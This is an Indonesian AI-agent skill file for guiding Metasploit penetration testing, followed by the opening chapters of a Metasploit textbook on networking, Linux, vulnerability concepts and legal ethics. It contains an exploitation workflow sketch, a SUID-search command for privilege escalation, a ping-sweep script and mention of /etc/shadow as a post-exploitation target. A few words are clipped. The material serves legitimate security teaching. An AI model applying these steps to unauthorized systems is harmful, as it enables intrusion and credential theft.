---
name: metasploit-hermes
description: >-
  Panduan lengkap Metasploit Framework untuk pengujian penetrasi 
license: Apache-2.0
version: 1.0.0
metadata:
  sumber: "Panduan Lengkap Metasploit Framework (Edisi Lengkap 2026, 519 hal.) + https://docs.metasploit.com/"
  bahasa: id
  kategori: keamanan-siber / authorized-pentest
---

# Metasploit untuk Hermes — Skill Entry Point

Skill ini memberi agen (Hermes, Claude, atau Custom GPT) kemampuan memandu
penggunaan **Metasploit Framework** untuk pengujian penetrasi 
Materi diringkas dari buku *Panduan Lengkap Metasploit Framework* (62 bab +
lampiran A–J) dan disinkronkan dengan dokumentasi resmi `https://docs.metasploit.com/`.

> ⚠️ **Prasyarat mutlak:** baca `DISCLAIMER.md` (§1) dan patuhi `AGENTS.md` (§2).


## Cara agen memakai skill ini

1. **Tentukan maksud pengguna** → petakan ke salah satu perintah slash
   (lihat tabel di `AGENTS.md` §2.5) atau ke berkas rujukan.
2. **Jalankan gerbang otorisasi** (`AGENTS.md` §2.1) sebelum apa pun yang
   menyentuh target nyata.
3. **Muat hanya rujukan yang relevan** dari `references/` (jangan muat semua).

4. **Tutup dengan pelaporan** bila ini bagian dari engagement.

## Peta berkas rujukan (`references/`)

| Berkas | Isi (bab buku) | Kapan dimuat |
|--------|----------------|--------------|
| `fondasi.md` | Bagian I — jaringan TCP/IP & OSI, Linux, CIA triad, hukum & | pemula / konsep dasar |
| `framework.md` | Bagian II — arsitektur, msfconsole, database/workspace, payload & **msfvenom**, **Meterpreter** | inti penggunaan MSF |
| `lab-metodologi.md` | Bab 9–10 — membangun lab legal terisolasi + **PTES** 7 fase | sebelum praktik |
| `blackbox.md` (§5) | Bagian III/VI/VII — **katalog studi kasus per-CVE** (black-box exploitation) | saat eksploitasi terpandu |
| `codereview.md` (§4) | Anatomi & **audit modul** Ruby Metasploit + dasar pengembangan modul | verifikasi/keamanan modul |
| `tools.md` (§6) | Bagian IV/VIII — Nmap, Bettercap, Burp, sqlmap, Hydra, Responder, BloodHound, John/Hashcat | integrasi alat |
| `pertahanan-pelaporan.md` | Bagian V — Blue Team, deteksi, mitigasi, **pelaporan** | sisi defensif / laporan |
| `mcp-otomasi.md` | Resource script + **Metasploit MCP Server (msfmcpd)** untuk agen AI | otomasi / integrasi agen |
| `referensi.md` | Lampiran A–J — perintah, port, katalog modul, glosarium, CVE | lookup cepat |

## Perintah slash (lihat `__init__.py`)

- `/msf` — playbook utama + metodologi
- `/msf-lab` — setup lab legal
- `/msf-recon` — panduan recon & enumerasi
- `/msf-scan <target>` — scanner non-destruktif (`scripts/scanner_kustom.py`)
- `/msf-exploit <layanan>` — eksploitasi terpandu (butuh otorisasi)
- `/msf-report` — rangka laporan

## Alur singkat end-to-end 

```
/msf-lab        → bangun Metasploitable + attacker VM di jaringan host-only
/msf-recon      → nmap + modul auxiliary/scanner/* untuk enumerasi
/msf-scan IP    → konfirmasi port & versi layanan (non-destruktif)
# analisis kerentanan → cocokkan versi ke modul (blackbox.md)
/msf-exploit samba   → use exploit/..., set RHOSTS/LHOST, run  (DI LAB)
# post-exploitation terukur (framework.md: Meterpreter)
/msf-report     → susun temuan + bukti + remediasi (pertahanan-pelaporan.md)
```
MAKALAH / TUGAS KEAMANAN SIBER  
**PANDUAN LENGKAP**  
**METASPLOIT FRAMEWORK**  
Pengujian Penetrasi yang  Fondasi hingga Mahir Reconnaissance • Eksploitasi • Post-Exploitation • Pertahanan  
Mencakup fondasi jaringan & Linux, arsitektur Metasploit,  
setup laboratorium legal, metodologi PTES,  
katalog studi kasus per-CVE, integrasi Nmap & Bettercap,  
serangan Active Directory, pertahanan, dan pelaporan.  
Edisi Lengkap 2026  
**Kata Pengantar**  
Keamanan siber bukan lagi topik pinggiran. Setiap organisasi yang memiliki data, layanan daring, atau sekadar jaringan kantor menjadi target potensial. Dalam lanskap ini, profesi *penetration tester* — penguji yang menyerang sistem secara sah untuk menemukan kelemahan sebelum penjahat melakukannya — menjadi salah satu keahlian paling dicari.  
Metasploit Framework adalah salah satu perkakas terpenting dalam gudang seorang penguji penetrasi. Ia menyatukan ribuan modul eksploitasi, payload, dan alat bantu dalam satu antarmuka yang konsisten. Namun, Metasploit hanyalah alat; nilainya bergantung sepenuhnya pada tangan yang memakainya dan tujuan penggunaannya. Palu yang sama dapat membangun rumah atau menghancurkan jendela.  
Buku ini ditulis dengan keyakinan bahwa cara terbaik mempelajari pertahanan adalah dengan memahami serangan secara mendalam — tetapi selalu di dalam pagar laboratorium yang aman dan legal. Oleh karena itu, pembaca akan menemukan dua benang merah di sepanjang halaman: pertama, setiap teknik dipraktikkan hanya pada mesin latihan yang sengaja dibuat rentan; kedua, setiap serangan disertai penjelasan tentang bagaimana organisasi dapat mendeteksi dan mencegahnya. Struktur buku ini mengikuti perjalanan belajar yang alami. **Bagian I** membangun fondasi: jaringan, sistem operasi, konsep keamanan, dan kerangka hukum-etika. **Bagian II** menyelami Metasploit itu sendiri serta cara membangun laboratorium.  
**Bagian III** menyajikan katalog studi kasus eksploitasi nyata terhadap kerentanan yang terdokumentasi, satu per satu. **Bagian IV** memperluas ke kombinasi dengan alat lain, aplikasi web, dan Active Directory. **Bagian V** menutup dengan pertahanan, pelaporan, dan lampiran referensi.  
Pembaca disarankan tidak hanya membaca, tetapi mempraktikkan setiap langkah di laboratorium sendiri. Keamanan adalah keterampilan, dan keterampilan hanya tumbuh melalui latihan. Selamat belajar, dan gunakan pengetahuan ini untuk melindungi, bukan merusak.  
**Daftar Isi Ringkas**  
**BAGIAN I — FONDASI**  
1. Pengantar Keamanan Siber dan Pengujian Penetrasi  
2. Fondasi Jaringan: TCP/IP, OSI, dan Port  
3. Fondasi Linux untuk Penguji Penetrasi  
4. Konsep Inti Keamanan dan Kerentanan  
5. Hukum, Etika, dan Aturan Keterlibatan  
**BAGIAN II — METASPLOIT DAN LABORATORIUM**  
1. Arsitektur Metasploit Framework  
2. Instalasi dan Antarmuka msfconsole  
3. Database, Workspace, dan Manajemen Data  
4. Membangun Laboratorium yang Legal dan Terisolasi  
5. Metodologi Pengujian Penetrasi (PTES)  
6. Payload, msfvenom, dan Encoder  
7. Meterpreter secara Mendalam  
**BAGIAN III — KATALOG STUDI KASUS EKSPLOITASI**  
1. Reconnaissance dan Information Gathering  
2. Scanning: Integrasi Nmap  
**5. Analisis Kerentanan**  
1. Studi Kasus: FTP (vsftpd 2.3.4)  
2. Studi Kasus: Samba usermap_script  
3. Studi Kasus: UnrealIRCd Backdoor  
4. Studi Kasus: distcc  
5. Studi Kasus: Java RMI  
6. Studi Kasus: Apache Tomcat Manager  
7. Studi Kasus: PHP CGI Argument Injection  
8. Studi Kasus: SMB — EternalBlue (MS17-010)  
9. Studi Kasus: RDP — BlueKeep (CVE-2019-0708)  
10. Studi Kasus: Shellshock (CVE-2014-6271)  
**BAGIAN IV — KOMBINASI ALAT DAN TEKNIK LANJUTAN**  
1. Kombinasi Metasploit dengan Alat Lain  
2. Bettercap dan Serangan Man-in-the-Middle  
3. Pemecahan Kata Sandi: John the Ripper & Hashcat  
4. Eksploitasi Aplikasi Web dan OWASP Top 10  
5. Serangan Active Directory di Laboratorium  
6. Privilege Escalation: Linux dan Windows  
7. Pivoting dan Pergerakan Lateral  
8. Automation dengan Resource Script  
**BAGIAN V — PERTAHANAN DAN PELAPORAN**  
1. Sudut Pandang Blue Team dan Mitigasi  
2. Pelaporan Hasil Pengujian  
**BAGIAN VI — KATALOG STUDI KASUS LAYANAN TAMBAHAN**  
1. Telnet dan Kredensial Default  
2. r-services (rlogin, rsh, rexec)  
3. Backdoor ingreslock  
4. MySQL  
5. PostgreSQL  
6. VNC  
7. NFS  
8. SMTP — Enumerasi Pengguna  
9. X11 dan Rangkuman Layanan  
**BAGIAN VII — KERENTANAN BERSEJARAH**  
1. Heartbleed  
2. Log4Shell  
3. Dirty COW  
4. PrintNightmare  
5. Spring4Shell  
**BAGIAN VIII — PENDALAMAN PERKAKAS**  
1. Burp Suite  
2. sqlmap  
3. Wireshark  
4. Hydra  
5. Responder  
6. BloodHound  
7. Nikto, Gobuster, dan Penemuan Web  
**BAGIAN IX — WAWASAN LUAS**  
1. Keamanan Nirkabel  
2. Rekayasa Sosial  
3. Keamanan Perangkat Bergerak  
4. Kriptografi untuk Penguji  
5. Respons Insiden  
6. Threat Hunting dan Tren Keamanan  
**LAMPIRAN**  
- A: Referensi Perintah Lengkap  
- B: Referensi Port dan Layanan  
- C: Katalog Modul Metasploit  
- D: Glosarium  
- E: Referensi CVE yang Dibahas  
- F: Bank Latihan dan Kunci Jawaban  
- G: Playbook Enumerasi per-Layanan  
- H: Skenario Lab Lengkap — Metasploitable 2  
- I: Ujian Akhir dan Soal Tambahan  
- J: Sumber Daya, Wordlist, dan Peta Belajar  
Penutup dan Jalur Belajar  
B A G I A N I  
**Fondasi**  
Sebelum menyentuh Metasploit, seorang penguji harus memahami medan  
tempurnya: jaringan, sistem operasi, prinsip keamanan, dan batas hukum.  
Bagian ini membangun dasar itu.  
**1. Pengantar Keamanan Siber dan Pengujian Penetrasi**  
- **1.1 Mengapa Keamanan Siber Penting**  
Dalam dua dekade terakhir, hampir setiap aspek kehidupan berpindah ke ranah  
digital: perbankan, kesehatan, pemerintahan, pendidikan, dan komunikasi pribadi.  
Pergeseran ini menghadirkan kemudahan luar biasa, tetapi juga permukaan serangan yang terus meluas. Setiap layanan daring, setiap aplikasi, dan setiap perangkat yang  
terhubung ke jaringan adalah titik yang berpotensi dieksploitasi. Keamanan siber  
adalah disiplin yang berupaya melindungi kerahasiaan, integritas, dan ketersediaan informasi dari ancaman-ancaman tersebut.  
Tiga pilar keamanan informasi dikenal sebagai **CIA Triad** :  
**Confidentiality (Kerahasiaan)**  
Menjamin bahwa informasi hanya dapat diakses oleh pihak yang berwenang.  
Pelanggaran kerahasiaan terjadi kdata sensitif bocor ke pihak yang tidak  
berhak.  
**Integrity (Integritas)**  
Menjamin bahwa informasi tidak diubah secara tidak sah. Pelanggaran integritas  
terjadi kdata dimodifikasi tanpa izin, misalnya saldo rekening yang diubah  
penyerang.  
**Availability (Ketersediaan)**  
Menjamin bahwa informasi dan layanan tersedia saat dibutuhkan. Serangan seperti  
*Denial of Service* menyerang pilar ini.  
Beberapa kerangka menambahkan dua pilar lagi: **Authenticity** (keaslian —  
— memastikan identitas benar) dan **Non-repudiation** (anti-penyangkalan  
memastikan pelaku tidak dapat menyangkal perbuatannya). Semua teknik yang dibahas dalam buku ini pada akhirnya berkaitan dengan menyerang atau  
mempertahankan pilar-pilar ini.  
**1.2 Siapa Para Pemain**  
Dunia keamanan siber dihuni beragam aktor dengan motivasi berbeda:  
  
|  |  |  |  
| - | - | - |  
| **Istilah** |  **Deskripsi** |  **Legalitas** |  
| White Hat |  Penguji etis yang bekerja dengan izin untuk memperkuat sistem |  Legal |  
| Black Hat |  Penyerang yang bertindak tanpa izin untuk keuntungan pribadi atau |  Ilegal |  
| perusakan |    |    |  
| Grey Hat |  Berada di antara keduanya; kadang melanggar aturan tanpa niat jahat |  Ambigu/berisiko |  
| Script |  Pemula yang menjalankan alat orang lain tanpa pemahaman mendalam |  Sering ilegal |  
| Kiddie |    |    |  
| Hacktivist |  Menyerang demi tujuan politik atau ideologi |  Ilegal |  
| APT |  *Advanced Persistent Threat*; kelompok terorganisir, sering disponsori negara |  Ilegal |  
  
   
Buku ini sepenuhnya berorientasi pada peran **White Hat** . Keterampilan teknis yang  
sama dapat digunakan oleh Black Hat, tetapi yang membedakan secara hukum dan  
moral adalah izin dan niat.  
**1.3 Jenis-Jenis Pengujian Keamanan**  
Istilah "pengujian keamanan" mencakup beberapa kegiatan yang sering dikacaukan:  
**Vulnerability Assessment**  
Mengidentifikasi dan mendaftar kerentanan tanpa mengeksploitasinya. Hasilnya  
berupa daftar prioritas kelemahan. Cepat dan luas, tetapi tidak membuktikan  
dampak nyata.  
**Penetration Testing**  
Melangkah lebih jauh dengan benar-benar mengeksploitasi kerentanan untuk membuktikan dampaknya. Lebih dalam, menuntut keahlian, dan menghasilkan  
bukti konkret.  
**Red Teaming**  
Simulasi serangan menyeluruh dan berkelanjutan yang meniru aktor nyata,  
termasuk social engineering dan serangan fisik. Mengukur kemampuan deteksi dan  
respons organisasi.  
**Bug Bounty**  
Program di mana organisasi mengundang peneliti independen menemukan  
kerentanan dengan imbalan hadiah, dalam aturan yang ditetapkan.  
**1.4 Jenis Pengujian Berdasarkan Pengetahuan Awal**  
  
|  |  |  |  
| - | - | - |  
| **Model** |  **Pengetahuan penguji** |  **Menyerupai** |  
| Black Box |  Nol; penguji tidak diberi informasi internal |  Penyerang luar |  
| Grey Box |  Sebagian; misalnya akun pengguna biasa |  Orang dalam terbatas / mitra |  
| White Box |  Penuh; termasuk kode sumber dan arsitektur |  Audit menyeluruh |  
  
   
Masing-masing memiliki kelebihan. Black box realistis tetapi memakan waktu; white  
box menyeluruh tetapi memerlukan keterbukaan penuh dari organisasi. Metasploit  
berguna di ketiganya, tetapi paling sering diasosiasikan dengan pengujian black/grey  
box terhadap layanan jaringan.  
**1.5 Siklus Hidup Serangan (Cyber Kill Chain)**  
Lockheed Martin memperkenalkan model *Cyber Kill Chain* yang membagi serangan  
menjadi tujuh tahap. Memahaminya membantu baik penyerang etis maupun  
pembela:  
1. **Reconnaissance** — mengumpulkan informasi target.  
2. **Weaponization** — menyiapkan muatan berbahaya.  
3. **Delivery** — mengantarkan muatan ke target.  
4. **Exploitation** — memicu kerentanan.  
5. **Installation** — memasang pijakan tetap.  
6. **Command & Control (C2)** — membangun kanal kendali.  
7. **Actions on Objectives** — mencapai tujuan akhir.  
Setiap tahap adalah peluang bagi pembela untuk memutus rantai. Metasploit  
menyentuh tahap 2 hingga 6 dalam konteks pengujian yang sah.  
**Catatan belajar.** Jangan terburu-buru ke tahap eksploitasi. Penguji  
berpengalaman menghabiskan porsi waktu terbesar pada reconnaissance. Informasi yang baik membuat eksploitasi menjadi mudah; informasi yang buruk  
membuatnya mustahil.  
**1.6 Peta Jalan Buku Ini**  
Setelah fondasi di Bagian I, pembaca akan membangun laboratorium dan mengenal  
Metasploit di Bagian II, lalu mempraktikkan eksploitasi nyata di Bagian III. Setiap studi  
kasus mengikuti pola yang sama — identifikasi, analisis, eksploitasi, pascaeksploitasi, mitigasi — sehingga pembaca menginternalisasi metodologi, bukan sekadar menghafal perintah.  
**2. Fondasi Jaringan: TCP/IP, OSI, dan Port**  
Mustahil menjadi penguji penetrasi yang baik tanpa memahami jaringan. Hampir  
semua serangan jarak jauh memanfaatkan cara komputer berkomunikasi. Bab ini  
merangkum konsep jaringan yang paling relevan.  
**2.1 Model OSI**  
Model *Open Systems Interconnection* membagi komunikasi jaringan menjadi tujuh  
lapisan. Meski ideal secara teoretis, model ini sangat membantu memahami di  
lapisan mana sebuah serangan bekerja.  
  
|  |  |  |  |  
| - | - | - | - |  
| **Lapisan** |  **Nama** |  **Contoh** |  **Contoh serangan** |  
| 7 |  Application |  HTTP, DNS, FTP |  SQLi, XSS |  
| 6 |  Presentation |  TLS, enkripsi |  Serangan SSL/TLS |  
| 5 |  Session |  Manajemen sesi |  Session hijacking |  
| 4 |  Transport |  TCP, UDP |  Port scanning, SYN flood |  
| 3 |  Network |  IP, ICMP |  IP spoofing |  
| 2 |  Data Link |  Ethernet, MAC, ARP |  ARP spoofing, MAC flooding |  
| 1 |  Physical |  Kabel, sinyal |  Penyadapan fisik |  
  
   
**2.2 Model TCP/IP**  
Dalam praktik, tumpukan yang benar-benar dipakai internet adalah TCP/IP, yang lebih  
ringkas:  
  
|  |  |  |  
| - | - | - |  
| **Lapisan TCP/IP** |  **Padanan OSI** |  **Protokol** |  
| Application |  5–7 |  HTTP, DNS, SSH, SMTP |  
| Transport |  4 |  TCP, UDP |  
| Internet |  3 |  IP, ICMP, ARP |  
| Link |  1–2 |  Ethernet, Wi-Fi |  
  
   
**2.3 TCP vs UDP**  
Dua protokol transport utama memiliki karakter berlawanan:  
**TCP (Transmission Control Protocol)**  
Berorientasi koneksi dan andal. Menggunakan *three-way handshake* (SYN →  
SYN/ACK → ACK) sebelum data mengalir, menjamin urutan dan pengiriman. Dipakai  
HTTP, SSH, FTP.  
**UDP (User Datagram Protocol)**  
Tanpa koneksi dan tanpa jaminan. Lebih cepat, dipakai DNS, DHCP, VoIP,  
streaming. Tidak ada handshake.  
Pemahaman *three-way handshake* penting karena banyak teknik pemindaian port  
(seperti SYN scan Nmap) memanfaatkan manipulasi handshake ini untuk mendeteksi  
port terbuka tanpa menyelesaikan koneksi penuh.  
**2.4 Port dan Layanan**  
Sebuah alamat IP mengidentifikasi mesin; *port* mengidentifikasi layanan di dalam  
mesin. Port berkisar 0–65535 dan dibagi menjadi *well-known* (0–1023), *registered*  
(1024–49151), dan *dynamic* (49152–65535). Penguji wajib menghafal port umum:  
  
|  |  |  |  |  
| - | - | - | - |  
| **Port** |  **Protokol** |  **Layanan** |  **Catatan keamanan** |  
| 21 |  TCP |  FTP |  Kredensial sering plaintext |  
| 22 |  TCP |  SSH |  Target brute-force umum |  
| 23 |  TCP |  Telnet |  Plaintext, usang, berbahaya |  
| 25 |  TCP |  SMTP |  Relay terbuka, enumerasi user |  
| 53 |  TCP/UDP |  DNS |  Zone transfer, tunneling |  
| 80 |  TCP |  HTTP |  Permukaan aplikasi web |  
| 110 |  TCP |  POP3 |  Email plaintext |  
| 139/445 |  TCP |  SMB/NetBIOS |  EternalBlue, enumerasi share |  
| 143 |  TCP |  IMAP |  Email |  
| 443 |  TCP |  HTTPS |  Web terenkripsi |  
| 3306 |  TCP |  MySQL |  Database, kredensial lemah |  
| 3389 |  TCP |  RDP |  BlueKeep, brute-force |  
| 5432 |  TCP |  PostgreSQL |  Database |  
| 8080 |  TCP |  HTTP-alt |  Panel admin, Tomcat |  
  
   
**2.5 Pengalamatan IP dan Subnetting**  
Alamat IPv4 terdiri atas 32 bit, ditulis dalam empat oktet (mis. 192.168.56.101).  
*Subnet mask* (mis. 255.255.255.0 atau /24) menentukan bagian jaringan dan bagian  
host. Memahami CIDR penting untuk menentukan ruang lingkup pemindaian:  
  
|  |  |  |  
| - | - | - |  
| **CIDR** |  **Mask** |  **Jumlah host** |  
| /24 |  255.255.255.0 |  254 |  
| /25 |  255.255.255.128 |  126 |  
| /16 |  255.255.0.0 |  65.534 |  
| /8 |  255.0.0.0 |  16.777.214 |  
  
   
Alamat privat (RFC 1918) — 10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16 — dipakai di  
jaringan internal dan tidak dapat dirutekan di internet. Laboratorium kita akan menggunakan rentang privat ini.  
**2.6 ARP dan Komunikasi Lokal**  
*Address Resolution Protocol* memetakan alamat IP ke alamat MAC fisik dalam satu  
segmen jaringan. ARP tidak memiliki autentikasi, sehingga rentan terhadap *spoofing*  
— dasar serangan Man-in-the-Middle yang dibahas pada bab Bettercap. Pemahaman  
ARP menjelaskan mengapa serangan lokal berbeda sifat dari serangan jarak jauh.  
**2.7 DNS**  
*Domain Name System* menerjemahkan nama (mis. contoh.id) menjadi alamat IP. Bagi  
penguji, DNS adalah sumber informasi kaya: catatan A, MX, NS, dan TXT dapat  
mengungkap infrastruktur. Teknik seperti *zone transfer* yang salah konfigurasi dapat membocorkan seluruh daftar host.  
**Latihan mandiri.** Di laboratorium, jalankan ip addr pada Kali dan pada mesin target, catat IP dan subnet keduanya, lalu pastikan keduanya berada di segmen  
yang sama sehingga dapat saling menjangkau.  
**3. Fondasi Linux untuk Penguji Penetrasi**  
Mayoritas perkakas keamanan berjalan di Linux, dan banyak target juga berbasis  
Linux. Penguasaan baris perintah Linux adalah keterampilan yang tidak bisa ditawar.  
**3.1 Mengapa Kali Linux**  
Kali Linux adalah distribusi berbasis Debian yang dirancang khusus untuk pengujian  
penetrasi. Ia sudah menyertakan ratusan alat — termasuk Metasploit, Nmap,  
Bettercap, John the Ripper, dan Wireshark — sehingga penguji tidak perlu memasang  
semuanya satu per satu. Alternatif lain termasuk Parrot OS dan BlackArch.  
**3.2 Struktur Direktori Linux**  
  
|  |  |  
| - | - |  
| **Direktori** |  **Isi** |  
| / |  Akar sistem berkas |  
| /bin, /usr/bin |  Program yang dapat dieksekusi |  
| /etc |  Berkas konfigurasi (mis. /etc/passwd, /etc/shadow) |  
| /home |  Direktori pengguna |  
| /root |  Direktori pengguna root |  
| /var |  Data variabel: log, basis data |  
| /tmp |  Berkas sementara, sering ditulis saat eksploitasi |  
| /proc |  Antarmuka kernel virtual |  
  
   
Dua berkas sangat penting bagi penguji: /etc/passwd (daftar akun) dan /etc/shadow  
(hash kata sandi). Mendapatkan isi shadow sering menjadi tujuan pasca-eksploitasi  
pada sistem Linux.  
**3.3 Perintah Dasar yang Wajib Dikuasai**  
  
|  |  |  
| - | - |  
| **Perintah** |  **Fungsi** |  
| ls -la |  Daftar berkas termasuk tersembunyi dan izin |  
| cd |  Berpindah direktori |  
| pwd |  Tampilkan direktori saat ini |  
| cat / less |  Menampilkan isi berkas |  
| grep |  Mencari pola dalam teks |  
| find |  Mencari berkas berdasarkan kriteria |  
| chmod / chown |  Mengubah izin / kepemilikan |  
| ps aux |  Daftar proses |  
| netstat -tulpn / ss |  Daftar koneksi dan port mendengarkan |  
| wget / curl |  Mengunduh berkas |  
| sudo |  Menjalankan perintah sebagai root |  
  
   
**3.4 Izin Berkas Linux**  
Izin Linux ditulis dalam tiga kelompok (pemilik, grup, lainnya) dengan tiga hak  
(baca=4, tulis=2, eksekusi=1). Misalnya chmod 755 berarti pemilik rwx, grup dan lainnya r-x. Bagi penguji, izin yang salah konfigurasi — seperti berkas yang dapat  
ditulis semua orang atau bit SUID pada program sensitif — adalah jalan umum untuk  
privilege escalation.  
**Mencari berkas SUID (potensi privilege escalation) find / -perm -4000 -type f 2>/dev/null**  
**3.5 Pengguna, Grup, dan Root**  
Root (UID 0) memiliki kuasa penuh. Tujuan banyak serangan Linux adalah mencapai  
root. Perintah id dan whoami memberi tahu siapa kita; sudo -l menunjukkan perintah  
apa yang boleh kita jalankan sebagai root — sering menjadi celah eskalasi.  
**3.6 Dasar Bash Scripting**  
Kemampuan menulis skrip bash sederhana mempercepat pekerjaan. Contoh skrip ping sweep manual:  
#!/bin/bash # Memindai host hidup di subnet lab /24 for i in \$(seq 1 254); do ping -c 1 -W 1 192.168.56.\$i > /dev/null 2>&1 && echo "192.168.56.\$i hidup" done  
Walau Metasploit mengotomatiskan banyak hal, memahami apa yang terjadi di baris perintah membuat Anda mampu beradaptasi kalat gagal. Alat adalah  
pelayan, bukan tuan.  
**4. Konsep Inti Keamanan dan Kerentanan**  
**4.1 Apa itu Kerentanan, Eksploitasi, dan Payload**  
**Kerentanan (Vulnerability)**  
Kelemahan dalam sistem yang dapat dimanfaatkan — kesalahan kode, salah  
konfigurasi, atau kelemahan desain.  
**Eksploitasi (Exploit)**  
Teknik atau kode yang memanfaatkan kerentanan untuk menimbulkan perilaku tak  
terduga, biasanya memperoleh akses.  
**Payload**  
Kode yang dijalankan setelah eksploitasi berhasil — misalnya membuka shell atau sesi Meterpreter.  
Analogi: kerentanan adalah pintu yang tidak terkunci, eksploitasi adalah tindakan membuka pintu itu, dan payload adalah apa yang Anda lakukan setelah masuk.  
**4.2 Klasifikasi Kerentanan Umum**  
  
|  |  |  
| - | - |  
| **Kategori** |  **Deskripsi** |  
| Buffer Overflow |  Menulis melebihi batas buffer memori, dapat membajak alur eksekusi |  
| Injection |  Memasukkan data jahat yang ditafsirkan sebagai perintah (SQLi, command injection) |  
| Broken Authentication |  Mekanisme autentikasi yang lemah atau dapat dilewati |  
| Misconfiguration |  Pengaturan default atau tidak aman |  
| Insecure Deserialization |  Memproses objek terserialisasi yang tidak tepercaya |  
| Race Condition |  Kelemahan akibat urutan operasi yang tidak terkendali |  
  
   
**4.3 CVE, CVSS, dan Basis Data Kerentanan**  
**CVE** ( *Common Vulnerabilities and Exposures* ) adalah sistem penomoran unik untuk kerentanan yang diketahui publik, mis. CVE-2017-0144 untuk EternalBlue. **CVSS** ( *Common Vulnerability Scoring System* ) memberi skor 0–10 berdasarkan tingkat  
keparahan. Basis data penting meliputi NVD (nvd.nist.gov), Exploit-DB (exploitdb.com), dan MITRE.  
  
|  |  |  
| - | - |  
| **Skor CVSS** |  **Tingkat** |  
| 0.0 |  None |  
| 0.1–3.9 |  Low |  
| 4.0–6.9 |  Medium |  
| 7.0–8.9 |  High |  
| 9.0–10.0 |  Critical |  
  
   
**4.4 Permukaan Serang dan Vektor**  
*Attack surface* adalah keseluruhan titik di mana penyerang dapat mencoba masuk:  
port terbuka, aplikasi web, antarmuka API, bahkan manusia (social engineering).  
*Attack vector* adalah jalur spesifik yang dipakai. Prinsip pertahanan kunci adalah  
**memperkecil permukaan serang** — mematikan layanan yang tidak perlu.  
- **4.5 Konsep Hashing dan Enkripsi**  
Kata sandi tidak boleh disimpan dalam teks biasa, melainkan sebagai *hash* satu arah  
(mis. SHA-256, bcrypt). Penyerang yang memperoleh hash berusaha  
memecahkannya dengan *brute-force* atau *dictionary attack* (lihat bab John the Ripper). Enkripsi, berbeda dari hashing, bersifat dua arah dan melindungi data saat  
transit (TLS) maupun saat diam.  
**4.6 Prinsip Pertahanan Mendasar**  
1. **Defense in depth** — berlapis, tidak bergantung satu kontrol.  
2. **Least privilege** — beri hak seminimal yang diperlukan.  
3. **Fail securely** — kegagalan tidak boleh membuka akses.  
4. **Keamanan bukan melalui ketersembunyian semata** — rahasia desain bukan  
pengganti kontrol nyata.  
**5. Hukum, Etika, dan Aturan Keterlibatan**  
Bab ini mungkin yang paling penting dari seluruh buku. Keterampilan teknis tanpa  
kompas adalah bahaya. Satu-satunya pembeda antara penguji profesional dan  
penjahat siber adalah **izin** .  
**5.1 Kerangka Hukum di Indonesia**  
Sebagaimana disebut pada halaman peringatan, UU ITE (UU 11/2008 sebagaimana  
diubah terakhir dengan UU 1/2024) mengatur perbuatan yang berkaitan dengan  
akses dan manipulasi sistem elektronik. Pasal-pasal kunci meliputi:  
  
|  |  |  
| - | - |  
| **Pasal** |  **Larangan** |  
| 30 |  Akses ilegal ke komputer/sistem orang lain |  
| 31 |  Intersepsi/penyadapan ilegal |  
| 32 |  Mengubah/menghapus/merusak informasi elektronik |  
| 33 |  Mengganggu sistem elektronik |  
| 34 |  Menyediakan perangkat untuk kejahatan di atas |  
| 35 |  Pemalsuan data elektronik |  
  
   
Perlu dicatat bahwa bahkan memiliki atau menyediakan alat dengan maksud  
melakukan kejahatan dapat dijerat. Namun, penggunaan alat yang sama untuk pengujian yang sah dengan izin adalah legal. Konteks dan niat menentukan.  
**5.2 Padanan Hukum Internasional**  
  
|  |  |  
| - | - |  
| **Negara** |  **Undang-undang** |  
| Amerika Serikat |  Computer Fraud and Abuse Act (CFAA) |  
| Inggris |  Computer Misuse Act 1990 |  
| Uni Eropa |  Directive 2013/40/EU |  
| Singapura |  Computer Misuse Act |  
  
   
**5.3 Aturan Keterlibatan (Rules of Engagement)**  
Sebelum pengujian apa pun di dunia nyata, dokumen *Rules of Engagement* (RoE) harus disepakati dan ditandatangani. Isinya mencakup:  
**Ruang lingkup** — alamat IP, domain, dan sistem mana yang boleh diuji, dan  
mana yang dilarang.  
**Jendela waktu** — kapan pengujian boleh dilakukan.  
**Metode yang diizinkan** — apakah social engineering, DoS, atau eksploitasi  
diizinkan.  
**Kontak darurat** — siapa yang dihubungi jika terjadi masalah.  
**Penanganan data** — bagaimana data sensitif yang ditemukan diperlakukan.  
**Klausul kerahasiaan** — NDA.  
Tanpa RoE tertulis, jangan pernah menguji sistem milik pihak lain — meskipun  
diminta secara lisan. Persetujuan lisan tidak melindungi Anda secara hukum.  
**5.4 Profesi**  
Di luar hukum, penguji terikat profesi:  
1. Hanya menguji dalam ruang lingkup yang diizinkan.  
2. Meminimalkan kerusakan dan gangguan.  
3. Melindungi kerahasiaan data yang ditemukan.  
4. Melaporkan temuan secara jujur dan lengkap.  
5. Tidak mengeksploitasi temuan untuk keuntungan pribadi.  
6. Membersihkan jejak (payload, akun) setelah pengujian.  
**5.5 Disclosure yang Bertanggung Jawab**  
Kseorang peneliti menemukan kerentanan di produk pihak ketiga, praktik  
terbaik adalah *responsible disclosure* : memberi tahu vendor secara pribadi dan memberi waktu memperbaiki sebelum mengumumkan ke publik. Ini melindungi  
pengguna sekaligus menghargai hak vendor untuk menambal.  
**5.6 Lingkungan Latihan yang Sah**  
Untuk berlatih tanpa risiko hukum, gunakan hanya:  
- Laboratorium virtual milik sendiri (dibahas di Bab 9).  
- Mesin latihan yang sengaja dibuat rentan (Metasploitable, DVWA, VulnHub).  
- Platform legal seperti Hack The Box, TryHackMe, PortSwigger Web Security  
Academy, dan OffSec Proving Grounds.  
- Program bug bounty resmi, dalam aturannya.  
Seluruh sisa buku ini berasumsi pembaca bekerja di salah satu lingkungan sah di  
atas. Tidak ada satu pun langkah yang ditujukan untuk sistem milik orang lain tanpa izin.  
B A G I A N I I  
**Metasploit dan Laboratorium**  
Mengenal kerangka kerja Metasploit secara menyeluruh — arsitektur, antarmuka,  
basis data, payload, dan Meterpreter — serta membangun laboratorium yang  
legal untuk mempraktikkannya.  
**6. Arsitektur Metasploit Framework**  
**6.1 Sejarah Singkat**  
